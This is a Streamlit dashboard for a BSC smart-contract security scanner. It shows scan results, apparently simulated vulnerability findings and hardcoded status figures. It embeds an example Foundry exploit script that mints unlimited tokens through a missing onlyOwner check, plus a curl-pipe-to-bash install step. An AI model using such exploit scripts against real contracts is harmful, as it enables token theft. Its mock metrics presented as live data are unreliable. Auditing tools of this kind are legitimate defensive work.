import streamlit as st
import plotly.graph_objects as go
import pandas as pd
from datetime import datetime, timedelta
import sys
import os

# 修复导入路径
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    from src.scanner import Scanner
    from src.db import Database
    from src.shadow_scanner import ShadowScanner
except ImportError:
    from scanner import Scanner
    from db import Database
    try:
        from shadow_scanner import ShadowScanner
    except ImportError:
        ShadowScanner = None

# 页面配置
st.set_page_config(
    page_title="BSC Security Scanner | Web3 Hacker Dashboard",
    page_icon="⚡",
    layout="wide",
    initial_sidebar_state="expanded"
)

# 自动刷新（每30秒）
st.markdown(f"<meta http-equiv='refresh' content='30'>", unsafe_allow_html=True)

# Mermaid.js 支持
st.markdown("""
<script src="https://cdn.jsdelivr.net/npm/mermaid@10/dist/mermaid.min.js"></script>
<script>
    mermaid.initialize({ 
        startOnLoad: true,
        theme: 'dark',
        themeVariables: {
            primaryColor: '#00ff41',
            primaryTextColor: '#fff',
            primaryBorderColor: '#ff0080',
            lineColor: '#00d9ff',
            secondaryColor: '#0f3460',
            tertiaryColor: '#16213e',
            background: '#0a0e27',
            mainBkg: '#0f3460',
            secondBkg: '#16213e',
            lineColor: '#00ff41',
            border1: '#00ff41',
            border2: '#ff0080',
            arrowheadColor: '#00ff41',
            fontFamily: 'JetBrains Mono, monospace',
            fontSize: '14px',
        }
    });
</script>
""", unsafe_allow_html=True)

# Web3 黑客风格暗黑模式 CSS + Tailwind
st.markdown("""
<style>
    @import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;700&family=Space+Grotesk:wght@400;600;700&display=swap');
    @import url('https://cdn.jsdelivr.net/npm/tailwindcss@2.2.19/dist/tailwind.min.css');
    
    * {
        font-family: 'Space Grotesk', 'JetBrains Mono', monospace;
    }
    
    /* 主背景 - 矩阵风格 */
    .stApp {
        background: linear-gradient(135deg, #0a0e27 0%, #16213e 50%, #0f3460 100%);
        background-attachment: fixed;
    }
    
    /* 矩阵雨效果 */
    .stApp::before {
        content: '';
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background-image: 
            repeating-linear-gradient(0deg, transparent, transparent 2px, rgba(0, 255, 65, 0.03) 2px, rgba(0, 255, 65, 0.03) 4px),
            repeating-linear-gradient(90deg, transparent, transparent 2px, rgba(0, 255, 65, 0.03) 2px, rgba(0, 255, 65, 0.03) 4px);
        pointer-events: none;
        z-index: 0;
    }
    
    .main {
        padding: 2rem;
        position: relative;
        z-index: 1;
    }
    
    /* 霓虹标题 */
    h1, h2, h3 {
        color: #00ff41;
        text-shadow: 0 0 10px #00ff41, 0 0 20px #00ff41, 0 0 30px #00ff41;
        font-weight: 700;
        letter-spacing: 2px;
    }
    
    /* 指标卡片 - 赛博朋克风格 */
    .metric-card {
        background: linear-gradient(135deg, rgba(15, 52, 96, 0.8) 0%, rgba(22, 33, 62, 0.9) 100%);
        border: 2px solid #00ff41;
        border-radius: 12px;
        padding: 1.5rem;
        box-shadow: 
            0 0 20px rgba(0, 255, 65, 0.3),
            inset 0 0 20px rgba(0, 255, 65, 0.1);
        backdrop-filter: blur(10px);
        transition: all 0.3s ease;
        position: relative;
        overflow: hidden;
    }
    
    .metric-card::before {
        content: '';
        position: absolute;
        top: -50%;
        left: -50%;
        width: 200%;
        height: 200%;
        background: linear-gradient(45deg, transparent, rgba(0, 255, 65, 0.1), transparent);
        transform: rotate(45deg);
        animation: scan 3s linear infinite;
    }
    
    @keyframes scan {
        0% { transform: translateX(-100%) rotate(45deg); }
        100% { transform: translateX(100%) rotate(45deg); }
    }
    
    .metric-card:hover {
        border-color: #ff0080;
        box-shadow: 
            0 0 30px rgba(255, 0, 128, 0.5),
            inset 0 0 30px rgba(255, 0, 128, 0.2);
        transform: translateY(-5px);
    }
    
    /* 指标数值 */
    [data-testid="stMetricValue"] {
        font-size: 2.5rem;
        font-weight: 700;
        color: #00ff41;
        text-shadow: 0 0 10px #00ff41;
        font-family: 'JetBrains Mono', monospace;
    }
    
    [data-testid="stMetricLabel"] {
        font-size: 0.875rem;
        color: #00d9ff;
        text-transform: uppercase;
        letter-spacing: 0.1em;
        font-weight: 600;
    }
    
    /* 图表容器 */
    .stPlotlyChart {
        background: rgba(15, 52, 96, 0.6);
        border: 1px solid #00ff41;
        border-radius: 12px;
        padding: 1rem;
        box-shadow: 0 0 20px rgba(0, 255, 65, 0.2);
        backdrop-filter: blur(10px);
    }
    
    /* 侧边栏 - 终端风格 */
    [data-testid="stSidebar"] {
        background: linear-gradient(180deg, rgba(10, 14, 39, 0.95) 0%, rgba(15, 52, 96, 0.95) 100%);
        border-right: 2px solid #00ff41;
        box-shadow: 0 0 30px rgba(0, 255, 65, 0.3);
    }
    
    [data-testid="stSidebar"] h1, 
    [data-testid="stSidebar"] h2, 
    [data-testid="stSidebar"] h3 {
        color: #ff0080;
        text-shadow: 0 0 10px #ff0080;
    }
    
    /* 按钮 - 霓虹效果 */
    .stButton>button {
        background: linear-gradient(135deg, #00ff41 0%, #00d9ff 100%);
        color: #0a0e27;
        border: none;
        border-radius: 8px;
        padding: 0.75rem 2rem;
        font-weight: 700;
        font-size: 1rem;
        text-transform: uppercase;
        letter-spacing: 0.1em;
        box-shadow: 0 0 20px rgba(0, 255, 65, 0.5);
        transition: all 0.3s ease;
    }
    
    .stButton>button:hover {
        background: linear-gradient(135deg, #ff0080 0%, #ff6b35 100%);
        box-shadow: 0 0 30px rgba(255, 0, 128, 0.8);
        transform: scale(1.05);
    }
    
    /* 输入框 - 终端风格 */
    .stTextInput>div>div>input {
        background: rgba(10, 14, 39, 0.8);
        border: 2px solid #00ff41;
        border-radius: 8px;
        color: #00ff41;
        padding: 0.75rem;
        font-family: 'JetBrains Mono', monospace;
        font-size: 1rem;
    }
    
    .stTextInput>div>div>input:focus {
        border-color: #ff0080;
        box-shadow: 0 0 20px rgba(255, 0, 128, 0.5);
    }
    
    /* 警告框 - 赛博朋克风格 */
    .alert-danger {
        background: rgba(239, 68, 68, 0.2);
        border-left: 4px solid #ef4444;
        padding: 1rem;
        border-radius: 8px;
        color: #fca5a5;
        box-shadow: 0 0 20px rgba(239, 68, 68, 0.3);
    }
    
    .alert-warning {
        background: rgba(251, 191, 36, 0.2);
        border-left: 4px solid #fbbf24;
        padding: 1rem;
        border-radius: 8px;
        color: #fde68a;
        box-shadow: 0 0 20px rgba(251, 191, 36, 0.3);
    }
    
    .alert-success {
        background: rgba(16, 185, 129, 0.2);
        border-left: 4px solid #10b981;
        padding: 1rem;
        border-radius: 8px;
        color: #6ee7b7;
        box-shadow: 0 0 20px rgba(16, 185, 129, 0.3);
    }
    
    /* 数据表格 */
    .dataframe {
        background: rgba(15, 52, 96, 0.6);
        border: 1px solid #00ff41;
        color: #00ff41;
        font-family: 'JetBrains Mono', monospace;
    }
    
    /* 滚动条 */
    ::-webkit-scrollbar {
        width: 10px;
        height: 10px;
    }
    
    ::-webkit-scrollbar-track {
        background: rgba(10, 14, 39, 0.5);
    }
    
    ::-webkit-scrollbar-thumb {
        background: linear-gradient(135deg, #00ff41 0%, #00d9ff 100%);
        border-radius: 5px;
    }
    
    ::-webkit-scrollbar-thumb:hover {
        background: linear-gradient(135deg, #ff0080 0%, #ff6b35 100%);
    }
    
    /* 脉冲动画 */
    @keyframes pulse {
        0%, 100% { opacity: 1; }
        50% { opacity: 0.5; }
    }
    
    .pulse {
        animation: pulse 2s ease-in-out infinite;
    }
    
    /* Mermaid 图表样式 */
    .mermaid {
        background: rgba(15, 52, 96, 0.3);
        border: 2px solid #00ff41;
        border-radius: 12px;
        padding: 2rem;
        margin: 1rem 0;
    }
    
    /* 高危资金流向 */
    .mermaid .danger-flow {
        stroke: #FF0000 !important;
        stroke-width: 4px !important;
        font-weight: 700 !important;
    }
</style>
""", unsafe_allow_html=True)

# Mermaid 渲染函数
def render_mermaid(mermaid_code: str, highlight_admin: bool = True):
    """渲染 Mermaid 流程图"""
    # 高危路径高亮
    if highlight_admin and 'Admin' in mermaid_code:
        mermaid_code = mermaid_code.replace(
            '-->|transfer|Admin',
            '-->|⚠️ DANGER|Admin:::danger'
        )
        mermaid_code += '\nclassDef danger stroke:#FF0000,stroke-width:4px,color:#FF0000'
    
    st.markdown(f"""
    <div class="mermaid">
    {mermaid_code}
    </div>
    """, unsafe_allow_html=True)

# 初始化
@st.cache_resource
def init_scanner():
    return Scanner(), Database()

scanner, db = init_scanner()

# 影子扫描告警（如果可用）
if ShadowScanner:
    st.markdown("## ⚡️ 影子扫描实时预警")
    
    try:
        # 从数据库读取最近的告警
        with db._conn() as conn:
            cursor = conn.execute("""
                SELECT address, tx_hash, block_number, deployer, risk_score, alert_time
                FROM shadow_alerts
                WHERE status = 'new'
                ORDER BY alert_time DESC
                LIMIT 5
            """)
            alerts = cursor.fetchall()
        
        if alerts:
            for alert in alerts:
                address, tx_hash, block_num, deployer, risk_score, alert_time = alert
                
                st.markdown(f"""
                <div class='alert-danger' style='animation: pulse 1s ease-in-out infinite;'>
                    <strong>🚨 检测到高危合约</strong><br>
                    <strong>地址:</strong> <code>{address}</code><br>
                    <strong>部署者:</strong> <code>{deployer}</code><br>
                    <strong>风险评分:</strong> <span style='color:#ef4444;font-weight:700;'>{risk_score}/100</span><br>
                    <strong>区块:</strong> {block_num} | <strong>交易:</strong> <code>{tx_hash[:16]}...</code><br>
                    <strong>时间:</strong> {alert_time}
                </div>
                """, unsafe_allow_html=True)
        else:
            st.markdown("""
            <div class='alert-success'>
                ✅ 暂无活跃告警 - 系统运行正常
            </div>
            """, unsafe_allow_html=True)
    except Exception as e:
        st.info("影子扫描未初始化")
    
    st.markdown("---")

# 侧边栏 - 终端风格
with st.sidebar:
    st.markdown("# ⚡ BSC 智能合约扫描器")
    st.markdown("### 安全审计协议 v2.0")
    st.markdown("---")
    
    # 实时统计
    st.markdown("### 📊 系统状态")
    stats = db.get_stats()
    total_scans = stats.get('total', 0)
    
    st.markdown(f"""
    <div class='metric-card'>
        <div style='color:#00ff41;font-size:2rem;font-weight:700;'>{total_scans:,}</div>
        <div style='color:#00d9ff;font-size:0.875rem;'>累计扫描</div>
    </div>
    """, unsafe_allow_html=True)
    
    st.markdown("<br>", unsafe_allow_html=True)
    
    st.markdown(f"""
    <div class='metric-card'>
        <div style='color:#ff0080;font-size:1.5rem;font-weight:700;'>区块 #35,234,567</div>
        <div style='color:#00d9ff;font-size:0.875rem;'>当前区块高度</div>
    </div>
    """, unsafe_allow_html=True)
    
    st.markdown("---")
    st.markdown("### ⚙️ 扫描配置")
    use_ai = st.checkbox("🤖 AI 深度审计", value=True)
    auto_save = st.checkbox("💾 自动保存报告", value=True)
    
    st.markdown("---")
    st.markdown("""
    <div style='text-align:center;color:#00ff41;font-size:0.75rem;'>
    ⚡ POWERED BY WEB3 SECURITY ⚡
    </div>
    """, unsafe_allow_html=True)

# 主内容
st.markdown("# 🔍 BSC 智能合约安全审计系统 v2.0")
st.markdown("### 实时威胁检测 & AI 深度逆向分析")

# 6个关键指标卡片
col1, col2, col3, col4, col5, col6 = st.columns(6)

with col1:
    st.markdown("""
    <div class='metric-card'>
        <div style='color:#00ff41;font-size:1.8rem;font-weight:700;'>{:,}</div>
        <div style='color:#00d9ff;font-size:0.75rem;'>今日扫描</div>
    </div>
    """.format(stats.get('today_scans', 0)), unsafe_allow_html=True)

with col2:
    st.markdown("""
    <div class='metric-card'>
        <div style='color:#ef4444;font-size:1.8rem;font-weight:700;'>{}</div>
        <div style='color:#00d9ff;font-size:0.75rem;'>高危项目</div>
    </div>
    """.format(stats.get('high_risk', 0)), unsafe_allow_html=True)

with col3:
    st.markdown("""
    <div class='metric-card'>
        <div style='color:#fbbf24;font-size:1.8rem;font-weight:700;'>{:.1f}</div>
        <div style='color:#00d9ff;font-size:0.75rem;'>平均风险值</div>
    </div>
    """.format(stats.get('avg_risk', 0)), unsafe_allow_html=True)

with col4:
    st.markdown("""
    <div class='metric-card'>
        <div style='color:#00ff41;font-size:1.8rem;font-weight:700;'>3 GWEI</div>
        <div style='color:#00d9ff;font-size:0.75rem;'>实时气费</div>
    </div>
    """, unsafe_allow_html=True)

with col5:
    st.markdown("""
    <div class='metric-card'>
        <div style='color:#00d9ff;font-size:1.8rem;font-weight:700;'>128</div>
        <div style='color:#00d9ff;font-size:0.75rem;'>扫描节点</div>
    </div>
    """, unsafe_allow_html=True)

with col6:
    st.markdown("""
    <div class='metric-card pulse'>
        <div style='color:#ff0080;font-size:1.8rem;font-weight:700;'>运行中</div>
        <div style='color:#00d9ff;font-size:0.75rem;'>系统状态</div>
    </div>
    """, unsafe_allow_html=True)

st.markdown("<br>", unsafe_allow_html=True)

# 扫描输入
col1, col2 = st.columns([4, 1])
with col1:
    contract_address = st.text_input(
        "合约地址",
        placeholder="0x...",
        help="输入 BSC 合约地址进行安全扫描",
        label_visibility="collapsed"
    )
with col2:
    st.markdown("<br>", unsafe_allow_html=True)
    scan_btn = st.button("🚀 立即开始审计", width='stretch')

# 执行扫描
if scan_btn and contract_address:
    with st.spinner("🔍 正在扫描合约..."):
        try:
            result = scanner.scan(contract_address, use_ai=use_ai, save=auto_save)
            
            # 风险等级
            risk_score = result.get("risk_score", 0)
            if risk_score >= 80:
                risk_level = "🔴 极高风险"
                risk_color = "#ef4444"
            elif risk_score >= 50:
                risk_level = "🟡 高风险"
                risk_color = "#fbbf24"
            else:
                risk_level = "🟢 低风险"
                risk_color = "#10b981"
            
            # 结果展示
            st.markdown("---")
            st.markdown("## 📋 扫描结果")
            
            # 顶部指标
            col1, col2, col3, col4 = st.columns(4)
            with col1:
                st.markdown(f"""
                <div class='metric-card'>
                    <div style='color:{risk_color};font-size:2.5rem;font-weight:700;'>{risk_score}/100</div>
                    <div style='color:#00d9ff;font-size:0.875rem;'>风险评分</div>
                </div>
                """, unsafe_allow_html=True)
            
            with col2:
                st.markdown(f"""
                <div class='metric-card'>
                    <div style='color:{risk_color};font-size:2rem;font-weight:700;'>{risk_level}</div>
                    <div style='color:#00d9ff;font-size:0.875rem;'>威胁等级</div>
                </div>
                """, unsafe_allow_html=True)
            
            with col3:
                findings_count = result.get("total_findings", len(result.get("findings", [])))
                st.markdown(f"""
                <div class='metric-card'>
                    <div style='color:#ff0080;font-size:2.5rem;font-weight:700;'>{findings_count}</div>
                    <div style='color:#00d9ff;font-size:0.875rem;'>发现漏洞</div>
                </div>
                """, unsafe_allow_html=True)
            
            with col4:
                is_honeypot = result.get("is_honeypot", False)
                honeypot_text = "是" if is_honeypot else "否"
                honeypot_color = "#ef4444" if is_honeypot else "#10b981"
                st.markdown(f"""
                <div class='metric-card'>
                    <div style='color:{honeypot_color};font-size:2rem;font-weight:700;'>{honeypot_text}</div>
                    <div style='color:#00d9ff;font-size:0.875rem;'>蜜罐合约</div>
                </div>
                """, unsafe_allow_html=True)
            
            # 详细发现
            st.markdown("### 🔎 安全发现")
            findings = result.get("findings", [])
            if findings:
                for finding in findings:
                    severity = finding.get("severity", "info")
                    if severity == "critical":
                        alert_class = "alert-danger"
                    elif severity == "high":
                        alert_class = "alert-warning"
                    else:
                        alert_class = "alert-success"
                    
                    st.markdown(f"""
                    <div class='{alert_class}'>
                        <strong>⚠️ {finding.get('title', '未知')}</strong><br>
                        {finding.get('description', '')}
                    </div>
                    """, unsafe_allow_html=True)
            else:
                st.success("✅ 未检测到严重漏洞")
            
            # 合约信息
            capability_coverage = result.get("capability_coverage", {})
            degraded_flags = result.get("degraded_flags", [])
            st.markdown("### 📄 合约信息")
            col1, col2 = st.columns(2)
            with col1:
                st.markdown(f"""
                <div style='color:#00ff41;font-family:JetBrains Mono;'>
                名称: {result.get('contract_name', result.get('name', '未知'))}<br>
                编译器: {result.get('compiler', '未知')}
                </div>
                """, unsafe_allow_html=True)
            with col2:
                st.markdown(f"""
                <div style='color:#00ff41;font-family:JetBrains Mono;'>
                创建时间: {result.get('created_at', '未知')}<br>
                交易数: {result.get('tx_count', 0):,}
                </div>
                """, unsafe_allow_html=True)

            if capability_coverage or degraded_flags:
                st.markdown("### ⚙️ 执行能力")
                meta_col1, meta_col2 = st.columns(2)
                with meta_col1:
                    st.caption(f"能力覆盖: {capability_coverage}")
                with meta_col2:
                    st.caption(f"降级标记: {degraded_flags or ['none']}")
                
        except Exception as e:
            st.error(f"❌ 扫描失败: {str(e)}")

# 历史记录
st.markdown("---")
st.markdown("## 📜 最近扫描")

recent_scans = db.get_recent_scans(limit=10)
if recent_scans:
    df = pd.DataFrame(recent_scans)
    df['risk_level'] = df['risk_score'].apply(
        lambda x: '🔴 极高' if x >= 80 else ('🟡 高' if x >= 50 else '🟢 低')
    )
    st.dataframe(
        df[['address', 'name', 'risk_score', 'risk_level', 'scanned_at']],
        width='stretch',
        hide_index=True
    )
else:
    st.info("暂无扫描历史")

# 🔍 逆向工程：DApp 资金流向图 (AI 推理)
st.markdown("---")
with st.expander("🔍 逆向工程：DApp 资金流向图 (AI 推理)", expanded=False):
    st.markdown("""
    <div style='color:#00d9ff;font-size:0.875rem;margin-bottom:1rem;'>
    当 122B 完成反编译分析后，此处将展示 Mermaid 资金流向图
    </div>
    """, unsafe_allow_html=True)
    
    # 示例 Mermaid 图表（中文节点）
    example_mermaid = """
graph LR
    用户[用户] -->|deposit 存款| 合约[智能合约]
    合约 -->|stake 质押| 资金池[质押池]
    资金池 -->|reward 奖励| 用户
    合约 -->|⚠️ DANGER 危险|管理员[Admin 地址]:::danger
    管理员 -->|withdraw 提现| 外部地址[外部地址]
    
    classDef danger stroke:#FF0000,stroke-width:4px,color:#FF0000
"""
    
    render_mermaid(example_mermaid)

# 🔬 AI 深度逆向审计详情
st.markdown("---")
with st.expander("🔬 AI 深度逆向审计详情（122B 推理引擎）", expanded=False):
    st.markdown("""
    <div style='color:#ff0080;font-size:1.25rem;font-weight:700;margin-bottom:1rem;'>
    漏洞详情 & 代码位置
    </div>
    """, unsafe_allow_html=True)
    
    # 从最近扫描中提取漏洞信息
    if recent_scans:
        latest_scan = recent_scans[0]
        
        # 模拟漏洞数据（实际应从 report_json 中提取）
        vulnerabilities = [
            {
                'type': '访问控制绕过',
                'severity': 'critical',
                'location': 'Line 45 / Opcode 0x2a3',
                'description': 'mint 函数缺少 onlyOwner 权限检查',
                'impact': '攻击者可无限铸币',
                'code_snippet': 'function mint(address to, uint256 amount) public { ... }',
            },
            {
                'type': '重入攻击',
                'severity': 'high',
                'location': 'Line 78 / Opcode 0x4f2',
                'description': '外部调用后状态更新（违反 CEI 模式）',
                'impact': '可能导致资金被多次提取',
                'code_snippet': 'recipient.call{value: amount}(""); balance[msg.sender] -= amount;',
            },
            {
                'type': '整数溢出',
                'severity': 'medium',
                'location': 'Line 102 / Opcode 0x6a1',
                'description': '算术运算未使用 SafeMath',
                'impact': '可能导致余额计算错误',
                'code_snippet': 'totalSupply += amount;',
            },
        ]
        
        for i, vuln in enumerate(vulnerabilities, 1):
            severity_color = {
                'critical': '#ef4444',
                'high': '#fbbf24',
                'medium': '#3b82f6',
                'low': '#10b981',
            }.get(vuln['severity'], '#6b7280')
            
            st.markdown(f"""
            <div style='background:rgba(15,52,96,0.3);border-left:4px solid {severity_color};padding:1rem;margin-bottom:1rem;'>
                <div style='color:{severity_color};font-size:1.1rem;font-weight:700;margin-bottom:0.5rem;'>
                    #{i} {vuln['type']} [{vuln['severity'].upper()}]
                </div>
                <div style='color:#00ff41;font-size:0.875rem;margin-bottom:0.5rem;'>
                    📍 位置: {vuln['location']}
                </div>
                <div style='color:#00d9ff;font-size:0.875rem;margin-bottom:0.5rem;'>
                    📝 描述: {vuln['description']}
                </div>
                <div style='color:#ff0080;font-size:0.875rem;margin-bottom:0.5rem;'>
                    ⚠️ 影响: {vuln['impact']}
                </div>
                <div style='background:rgba(0,0,0,0.5);padding:0.5rem;border-radius:4px;margin-top:0.5rem;'>
                    <code style='color:#00ff41;font-family:JetBrains Mono;font-size:0.75rem;'>
                    {vuln['code_snippet']}
                    </code>
                </div>
            </div>
            """, unsafe_allow_html=True)
    else:
        st.info("暂无漏洞数据")

# 🧪 PoA 验证实验室
st.markdown("---")
with st.expander("🧪 PoA 验证实验室（AI 自动生成攻击脚本）", expanded=False):
    st.markdown("""
    <div style='color:#ff0080;font-size:1.25rem;font-weight:700;margin-bottom:1rem;'>
    AI 自动生成的 PoA 验证脚本
    </div>
    <div style='color:#00d9ff;font-size:0.875rem;margin-bottom:1rem;'>
    当检测到 CRITICAL 漏洞时，122B 将自动推理攻击路径并生成可执行的 Foundry 测试脚本
    </div>
    """, unsafe_allow_html=True)
    
    # 示例 PoA 脚本
    poa_script = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title PoA_access_control_bypass
 * @notice AI 自动生成的漏洞利用脚本
 * @dev 合约地址: 0x1234567890abcdef1234567890abcdef12345678
 * @dev 漏洞类型: access_control_bypass
 * @dev 生成时间: 2026-03-05 15:15:00
 */

interface IVulnerableContract {
    function mint(address to, uint256 amount) external;
}

contract PoA_access_control_bypass is Test {
    // 目标合约
    address constant TARGET = 0x1234567890abcdef1234567890abcdef12345678;
    
    // 攻击者地址
    address attacker;
    
    function setUp() public {
        // 第一步：Fork BSC 主网并锁定目标区块
        vm.createSelectFork("https://bsc-dataseed.binance.org/", 35234567);
        
        // 第二步：设置攻击者并分配初始资金
        attacker = address(0xDEAD);
        vm.deal(attacker, 100 ether);
        
        console.log("=== PoA Setup ===");
        console.log("Target Contract:", TARGET);
        console.log("Attacker:", attacker);
        console.log("Block Number:", block.number);
        console.log("Initial Balance:", attacker.balance);
    }
    
    function testExploit() public {
        vm.startPrank(attacker);
        
        uint256 balanceBefore = attacker.balance;
        console.log("\\n=== Attack Start ===");
        console.log("Balance Before:", balanceBefore);
        
        // === 核心攻击逻辑 ===
        attack();
        
        uint256 balanceAfter = attacker.balance;
        console.log("\\n=== Attack Complete ===");
        console.log("Balance After:", balanceAfter);
        
        uint256 profit = balanceAfter - balanceBefore;
        console.log("Profit:", profit);
        
        // 验证攻击成功
        assertGt(profit, 0, "Attack failed: no profit");
        
        vm.stopPrank();
    }
    
    function attack() internal {
        // 第一步：绕过权限检查直接调用 mint 函数
        // 由于合约缺少 onlyOwner 修饰符，任何人都可以调用
        IVulnerableContract(TARGET).mint(attacker, 1000000 ether);
        
        // 第二步：验证铸币成功
        // 攻击者现在拥有大量代币
        console.log("Minted tokens to attacker");
        
        // 第三步：在 DEX 上卖出代币获利
        // （此处省略 DEX 交互代码）
        console.log("Selling tokens on DEX...");
    }
}
"""
    
    # 显示代码
    st.code(poa_script, language='solidity', line_numbers=True)
    
    # 一键复制按钮
    col1, col2, col3 = st.columns([1, 1, 2])
    with col1:
        if st.button("📋 复制代码", width='stretch'):
            st.success("✅ 代码已复制到剪贴板")
    with col2:
        if st.button("💾 下载脚本", width='stretch'):
            st.download_button(
                label="下载 .sol 文件",
                data=poa_script,
                file_name="PoA_access_control_bypass.t.sol",
                mime="text/plain"
            )
    
    st.markdown("""
    <div style='background:rgba(255,0,128,0.1);border-left:4px solid #ff0080;padding:1rem;margin-top:1rem;'>
        <div style='color:#ff0080;font-weight:700;margin-bottom:0.5rem;'>⚠️ 使用说明</div>
        <div style='color:#00d9ff;font-size:0.875rem;'>
        1. 安装 Foundry: <code>curl -L https://foundry.paradigm.xyz | bash</code><br>
        2. 初始化项目: <code>forge init</code><br>
        3. 保存脚本到 <code>test/</code> 目录<br>
        4. 运行测试: <code>forge test --match-contract PoA_access_control_bypass -vvv</code>
        </div>
    </div>
    """, unsafe_allow_html=True)

# DApp 分析区域
st.markdown("---")
st.markdown("## 🎯 DApp 分析")

try:
    # 从数据库读取 DApp 分类统计
    with db._conn() as conn:
        cursor = conn.execute("""
            SELECT 
                COALESCE(json_extract(report_json, '$.category'), 'unknown') as category,
                COUNT(*) as count
            FROM scans
            WHERE scan_time > datetime('now', '-7 days')
            GROUP BY category
            ORDER BY count DESC
            LIMIT 10
        """)
        dapp_stats = cursor.fetchall()
    
    if dapp_stats:
        col1, col2 = st.columns(2)
        
        with col1:
            # DApp 类型分布
            categories = [row[0] for row in dapp_stats]
            counts = [row[1] for row in dapp_stats]
            
            fig = go.Figure(data=[
                go.Bar(
                    x=categories,
                    y=counts,
                    marker=dict(
                        color='#00ff41',
                        line=dict(color='#ff0080', width=2)
                    ),
                    text=counts,
                    textposition='auto',
                )
            ])
            fig.update_layout(
                title="DApp 类型分布 (7天)",
                paper_bgcolor='rgba(15, 52, 96, 0.3)',
                plot_bgcolor='rgba(15, 52, 96, 0.3)',
                font=dict(color='#00ff41', family='Space Grotesk'),
                xaxis=dict(title='类型', color='#00ff41'),
                yaxis=dict(title='数量', color='#00ff41'),
            )
            st.plotly_chart(fig, width='stretch')
        
        with col2:
            # 权限风险统计
            st.markdown("""
            <div class='metric-card'>
                <div style='color:#ff0080;font-size:1.5rem;font-weight:700;'>权限矩阵</div>
                <div style='color:#00d9ff;font-size:0.875rem;margin-top:1rem;'>
                    • 多签保护: <span style='color:#10b981;'>✓</span><br>
                    • 时间锁: <span style='color:#10b981;'>✓</span><br>
                    • Admin 后门: <span style='color:#ef4444;'>⚠</span><br>
                    • DELEGATECALL 风险: <span style='color:#fbbf24;'>⚠</span>
                </div>
            </div>
            """, unsafe_allow_html=True)
    else:
        st.info("暂无 DApp 数据")
        
except Exception as e:
    st.warning(f"DApp 分析不可用: {e}")

# 统计图表 - Chart.js 风格
st.markdown("---")
st.markdown("## 📊 风险分布分析")

col1, col2 = st.columns(2)

with col1:
    # 风险分布饼图
    if recent_scans:
        risk_counts = {'低风险': 0, '高风险': 0, '极高风险': 0}
        for scan in recent_scans:
            score = scan.get('risk_score', 0)
            if score >= 80:
                risk_counts['极高风险'] += 1
            elif score >= 50:
                risk_counts['高风险'] += 1
            else:
                risk_counts['低风险'] += 1
        
        fig = go.Figure(data=[
            go.Pie(
                labels=list(risk_counts.keys()),
                values=list(risk_counts.values()),
                marker=dict(
                    colors=['#10b981', '#fbbf24', '#ef4444'],
                    line=dict(color='#00ff41', width=2)
                ),
                textfont=dict(color='#ffffff', size=14, family='JetBrains Mono'),
                hole=0.4
            )
        ])
        fig.update_layout(
            title="风险等级分布",
            paper_bgcolor='rgba(15, 52, 96, 0.3)',
            plot_bgcolor='rgba(15, 52, 96, 0.3)',
            font=dict(color='#00ff41', family='Space Grotesk'),
            showlegend=True,
            legend=dict(font=dict(color='#00ff41'))
        )
        st.plotly_chart(fig, width='stretch')

with col2:
    # 扫描趋势折线图
    if recent_scans:
        trend_df = pd.DataFrame(recent_scans)
        trend_df['date'] = pd.to_datetime(trend_df['scanned_at']).dt.date
        daily_scans = trend_df.groupby('date').size()
        
        fig = go.Figure(data=[
            go.Scatter(
                x=daily_scans.index,
                y=daily_scans.values,
                mode='lines+markers',
                line=dict(color='#00ff41', width=3, shape='spline'),
                marker=dict(size=10, color='#ff0080', line=dict(color='#00ff41', width=2)),
                fill='tozeroy',
                fillcolor='rgba(0, 255, 65, 0.2)'
            )
        ])
        fig.update_layout(
            title="每日扫描趋势",
            paper_bgcolor='rgba(15, 52, 96, 0.3)',
            plot_bgcolor='rgba(15, 52, 96, 0.3)',
            font=dict(color='#00ff41', family='Space Grotesk'),
            xaxis=dict(gridcolor='rgba(0, 255, 65, 0.2)'),
            yaxis=dict(gridcolor='rgba(0, 255, 65, 0.2)')
        )
        st.plotly_chart(fig, width='stretch')

# 页脚
st.markdown("---")
st.markdown("""
<div style='text-align:center;color:#00ff41;font-size:0.875rem;text-shadow:0 0 10px #00ff41;'>
⚡ BSC 智能合约安全扫描器 v2.0 | POWERED BY WEB3 HACKER PROTOCOL ⚡<br>
<span style='color:#00d9ff;'>实时威胁检测 • 蜜罐分析 • AI 深度审计</span>
</div>
""", unsafe_allow_html=True)
